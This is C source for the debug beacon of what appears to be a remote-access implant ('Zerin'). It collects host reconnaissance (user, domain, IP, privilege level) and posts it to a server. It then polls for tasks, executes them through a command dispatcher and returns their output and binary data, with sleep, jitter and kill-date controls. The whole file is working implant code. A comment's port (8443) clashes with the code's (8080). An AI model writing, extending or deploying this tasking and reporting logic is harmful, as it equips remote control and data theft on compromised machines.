#include "zerin.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>

#if defined(_WIN32) && defined(_DEBUG)

#include <winhttp.h>

// ============================================================================
// Debug mode: plaintext JSON beacon over HTTP
//
// Bypasses the encrypted binary protocol so the agent can talk to the
// server without valid crypto keys.  Only compiled in _DEBUG builds.
// ============================================================================

// Escape a C string for embedding in JSON (handles \, ", and control chars).
static size_t json_escape(char *dst, size_t cap, const char *src) {
    size_t j = 0;
    if (cap == 0) return 0;
    for (size_t i = 0; src[i] && j + 7 < cap; i++) {
        unsigned char c = (unsigned char)src[i];
        switch (c) {
            case '\\': dst[j++] = '\\'; dst[j++] = '\\'; break;
            case '"':  dst[j++] = '\\'; dst[j++] = '"';  break;
            case '\n': dst[j++] = '\\'; dst[j++] = 'n';  break;
            case '\r': dst[j++] = '\\'; dst[j++] = 'r';  break;
            case '\t': dst[j++] = '\\'; dst[j++] = 't';  break;
            case '\b': dst[j++] = '\\'; dst[j++] = 'b';  break;
            case '\f': dst[j++] = '\\'; dst[j++] = 'f';  break;
            default:
                if (c < 0x20) {
                    j += (size_t)snprintf(dst + j, cap - j, "\\u%04x", c);
                } else {
                    dst[j++] = (char)c;
                }
                break;
        }
    }
    dst[j] = '\0';
    return j;
}

// POST JSON to http://127.0.0.1:8443/<endpoint>.
static int debug_post_json(const char *endpoint, const char *json,
                           char **out_response, size_t *out_len) {
    HINTERNET session = NULL, connect = NULL, request = NULL;
    wchar_t ep_wide[256];
    int ret = -1;

    *out_response = NULL;
    *out_len = 0;

    if (strlen(endpoint) >= 256) {
        // Truncation would occur
        return -1;
    }
    if (MultiByteToWideChar(CP_UTF8, 0, endpoint, -1, ep_wide, 256) == 0)
        return -1;

    session = WinHttpOpen(L"ZerinDebug/1.0",
                          WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                          WINHTTP_NO_PROXY_NAME,
                          WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) goto done;

    connect = WinHttpConnect(session, L"127.0.0.1", 8080, 0);
    if (!connect) goto done;

    request = WinHttpOpenRequest(connect, L"POST", ep_wide, NULL,
                                 WINHTTP_NO_REFERER,
                                 WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
    if (!request) goto done;

    WinHttpAddRequestHeaders(request,
        L"Content-Type: application/json\r\n",
        (ULONG)-1L, WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);

    DWORD json_len = (DWORD)strlen(json);
    if (!WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            (LPVOID)json, json_len, json_len, 0))
        goto done;

    if (!WinHttpReceiveResponse(request, NULL))
        goto done;

    DWORD status = 0, status_size = sizeof(status);
    WinHttpQueryHeaders(request,
        WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
        WINHTTP_HEADER_NAME_BY_INDEX, &status, &status_size,
        WINHTTP_NO_HEADER_INDEX);
    if (status != 200) goto done;

    // Read response body
    size_t total = 0, cap = 4096;
    char *buf = (char *)malloc(cap);
    if (!buf) goto done;

    DWORD avail, bread;
    while (WinHttpQueryDataAvailable(request, &avail) && avail > 0) {
        if (total + avail + 1 >= cap) {
            cap = (total + avail + 1) * 2;
            char *nb = (char *)realloc(buf, cap);
            if (!nb) { free(buf); goto done; }
            buf = nb;
        }
        if (!WinHttpReadData(request, buf + total, avail, &bread)) {
            free(buf); goto done;
        }
        total += bread;
    }
    buf[total] = '\0';

    *out_response = buf;
    *out_len = total;
    ret = 0;

done:
    if (request) WinHttpCloseHandle(request);
    if (connect) WinHttpCloseHandle(connect);
    if (session) WinHttpCloseHandle(session);
    return ret;
}

// Find a JSON string value by key: "key":"value"
static const char *json_find_str(const char *json, const char *key,
                                  size_t *vlen) {
    char search[128];
    snprintf(search, sizeof(search), "\"%s\":\"", key);
    const char *p = strstr(json, search);
    if (!p) { *vlen = 0; return NULL; }
    p += strlen(search);
    const char *end = p;
    while (*end && *end != '"') {
        if (*end == '\\') {
            end++;
            if (!*end) break;
        }
        end++;
    }
    *vlen = (size_t)(end - p);
    return p;
}

// ============================================================================
// debug_checkin — POST system info as JSON to /api/debug/checkin
// ============================================================================
int debug_checkin(zerin_agent_t *agent) {
    checkin_t ci;
    recon_gather_checkin(&ci, agent->config.agent_id,
                         agent->config.sleep_interval,
                         agent->config.jitter_percent,
                         agent->config.kill_date);

    char esc_id[64], esc_host[512], esc_user[512], esc_domain[512];
    char esc_ip[128], esc_os[512], esc_arch[16], esc_proc[520];

    json_escape(esc_id,     sizeof(esc_id),     ci.agent_id);
    json_escape(esc_host,   sizeof(esc_host),   ci.hostname);
    json_escape(esc_user,   sizeof(esc_user),   ci.username);
    json_escape(esc_domain, sizeof(esc_domain), ci.domain);
    json_escape(esc_ip,     sizeof(esc_ip),     ci.internal_ip);
    json_escape(esc_os,     sizeof(esc_os),     ci.os_version);
    json_escape(esc_arch,   sizeof(esc_arch),   ci.arch);
    json_escape(esc_proc,   sizeof(esc_proc),   ci.process_name);

    char json[4096];
    snprintf(json, sizeof(json),
        "{"
        "\"agent_id\":\"%s\","
        "\"hostname\":\"%s\","
        "\"username\":\"%s\","
        "\"domain\":\"%s\","
        "\"internal_ip\":\"%s\","
        "\"pid\":%lu,"
        "\"ppid\":%lu,"
        "\"os_version\":\"%s\","
        "\"arch\":\"%s\","
        "\"process_name\":\"%s\","
        "\"elevated\":%s,"
        "\"integrity_level\":%lu,"
        "\"sleep_interval\":%lu,"
        "\"jitter_percent\":%lu,"
        "\"kill_date\":%lld"
        "}",
        esc_id, esc_host, esc_user, esc_domain, esc_ip,
        (unsigned long)ci.pid, (unsigned long)ci.ppid,
        esc_os, esc_arch, esc_proc,
        ci.elevated ? "true" : "false",
        (unsigned long)ci.integrity_level,
        (unsigned long)ci.sleep_interval,
        (unsigned long)ci.jitter_percent,
        (long long)ci.kill_date);

    char *resp = NULL;
    size_t resp_len = 0;
    int rc = debug_post_json("/api/debug/checkin", json, &resp, &resp_len);
    if (resp) free(resp);

    if (rc == 0) {
        agent->session_established = true;
        printf("[DEBUG] Checked in: %s (%s@%s)\n",
               ci.agent_id, ci.username, ci.hostname);
    } else {
        printf("[DEBUG] Checkin failed!\n");
    }
    return rc;
}

// ============================================================================
// debug_beacon_loop — periodic JSON beacons to /api/debug/beacon
// ============================================================================
int debug_beacon_loop(zerin_agent_t *agent) {
    while (agent->running) {
        if (config_is_expired(&agent->config)) {
            agent->running = false;
            break;
        }

        // Build beacon request (no results to send)
        // Escape agent_id to prevent JSON injection
        char esc_aid[128];
        json_escape(esc_aid, sizeof(esc_aid), agent->config.agent_id);
        char req_json[512];
        snprintf(req_json, sizeof(req_json),
                 "{\"agent_id\":\"%s\",\"results\":[]}",
                 esc_aid);

        char *resp = NULL;
        size_t resp_len = 0;

        if (debug_post_json("/api/debug/beacon", req_json,
                            &resp, &resp_len) == 0 && resp) {
            // Parse tasks from: {"tasks":[{...},{...}]}
            const char *p = strstr(resp, "\"tasks\":[");
            if (p) {
                p = strchr(p, '[') + 1;

                while (*p) {
                    const char *obj = strchr(p, '{');
                    if (!obj) break;

                    // Find matching closing brace
                    int depth = 0;
                    const char *obj_end = obj;
                    do {
                        if (*obj_end == '{') depth++;
                        else if (*obj_end == '}') depth--;
                        if (depth > 0) obj_end++;
                    } while (depth > 0 && *obj_end);
                    if (depth > 0) break; // malformed JSON, bail
                    obj_end++; // past closing brace

                    size_t obj_len = (size_t)(obj_end - obj);
                    char *tj = (char *)malloc(obj_len + 1);
                    if (!tj) break;
                    memcpy(tj, obj, obj_len);
                    tj[obj_len] = '\0';

                    // Extract task_id and command
                    size_t tid_len = 0, cmd_len = 0;
                    const char *tid = json_find_str(tj, "task_id", &tid_len);
                    const char *cmd = json_find_str(tj, "command", &cmd_len);

                    if (tid && cmd && tid_len < 37 && cmd_len < 64) {
                        task_t task;
                        memset(&task, 0, sizeof(task));
                        memcpy(task.task_id, tid, tid_len);
                        task.task_id[tid_len] = '\0';
                        memcpy(task.command, cmd, cmd_len);
                        task.command[cmd_len] = '\0';

                        // Parse args: "args":["a","b"]
                        const char *args_p = strstr(tj, "\"args\":[");
                        if (args_p) {
                            args_p = strchr(args_p, '[') + 1;
                            while (*args_p && *args_p != ']' &&
                                   task.num_args < TASK_MAX_ARGS) {
                                if (*args_p == '"') {
                                    args_p++;
                                    const char *ae = args_p;
                                    while (*ae && *ae != '"') {
                                        if (*ae == '\\') {
                                            ae++;
                                            if (!*ae) break;
                                        }
                                        ae++;
                                    }
                                    size_t alen = (size_t)(ae - args_p);
                                    task.args[task.num_args] =
                                        (char *)malloc(alen + 1);
                                    if (task.args[task.num_args]) {
                                        memcpy(task.args[task.num_args],
                                               args_p, alen);
                                        task.args[task.num_args][alen] = '\0';
                                        task.num_args++;
                                    }
                                    args_p = ae + 1;
                                } else {
                                    args_p++;
                                }
                            }
                        }

                        // Handle special commands
                        if (strcmp(task.command, "sleep") == 0) {
                            if (task.num_args >= 1) {
                                int val = atoi(task.args[0]);
                                if (val > 0 && val <= 86400)
                                    agent->config.sleep_interval = (uint32_t)val;
                            }
                            if (task.num_args >= 2) {
                                int val = atoi(task.args[1]);
                                if (val >= 0 && val <= 50)
                                    agent->config.jitter_percent = (uint32_t)val;
                            }
                            printf("[DEBUG] Sleep -> %us / %u%%\n",
                                   agent->config.sleep_interval,
                                   agent->config.jitter_percent);
                        } else if (strcmp(task.command, "exit") == 0) {
                            printf("[DEBUG] Exit received\n");
                            agent->running = false;
                            for (uint32_t a = 0; a < task.num_args; a++)
                                if (task.args[a]) free(task.args[a]);
                            free(tj);
                            goto debug_loop_done;
                        } else {
                            printf("[DEBUG] Task %s: %s\n",
                                   task.task_id, task.command);

                            task_result_t result;
                            command_dispatch(&task, &result, agent->cwd);

                            // Send result back — use dynamic buffers
                            // for commands that produce large output.
                            size_t out_raw = result.output ?
                                strlen(result.output) : 0;
                            size_t esc_out_cap = (out_raw * 2) + 64;
                            if (esc_out_cap < 4096) esc_out_cap = 4096;
                            char *esc_out = (char *)calloc(1, esc_out_cap);
                            char esc_err[1024] = "";
                            if (esc_out && result.output)
                                json_escape(esc_out, esc_out_cap,
                                            result.output);
                            if (result.error_message)
                                json_escape(esc_err, sizeof(esc_err),
                                            result.error_message);

                            // Base64-encode binary data if present
                            extern char *base64_encode(const uint8_t *data,
                                                       size_t len,
                                                       size_t *out_len);
                            char *b64_data = NULL;
                            size_t b64_len = 0;
                            if (result.data && result.data_len > 0) {
                                b64_data = base64_encode(result.data,
                                                         result.data_len,
                                                         &b64_len);
                                printf("[DEBUG] Data: %zu bytes -> %zu b64\n",
                                       result.data_len, b64_len);
                            }

                            // Allocate buffer large enough for JSON + output + b64
                            size_t rj_size = 2048 + esc_out_cap + b64_len;
                            char *rj = (char *)malloc(rj_size);
                            if (rj) {
                                snprintf(rj, rj_size,
                                    "{\"agent_id\":\"%s\",\"results\":[{"
                                    "\"task_id\":\"%s\","
                                    "\"success\":%s,"
                                    "\"output\":\"%s\","
                                    "\"data\":\"%s\","
                                    "\"error_code\":%d,"
                                    "\"error_message\":\"%s\""
                                    "}]}",
                                    agent->config.agent_id,
                                    task.task_id,
                                    result.success ? "true" : "false",
                                    esc_out ? esc_out : "",
                                    b64_data ? b64_data : "",
                                    (int)result.error_code,
                                    esc_err);

                                char *rr = NULL;
                                size_t rrl = 0;
                                debug_post_json("/api/debug/beacon",
                                                rj, &rr, &rrl);
                                if (rr) free(rr);
                                free(rj);
                            }
                            if (esc_out) free(esc_out);
                            if (b64_data) free(b64_data);

                            printf("[DEBUG] -> %s: %s\n",
                                   result.success ? "OK" : "ERR",
                                   result.output ? result.output : "(none)");
                            task_result_free(&result);
                        }

                        // Free args
                        for (uint32_t a = 0; a < task.num_args; a++)
                            if (task.args[a]) free(task.args[a]);
                    }
                    free(tj);
                    p = obj_end;
                }
            }
            free(resp);
        } else {
            printf("[DEBUG] Beacon failed\n");
        }

debug_loop_done:
        printf("[DEBUG] Sleeping %us...\n", agent->config.sleep_interval);
        Sleep(agent->config.sleep_interval * 1000);
    }

    return 0;
}

#endif // _WIN32 && _DEBUG
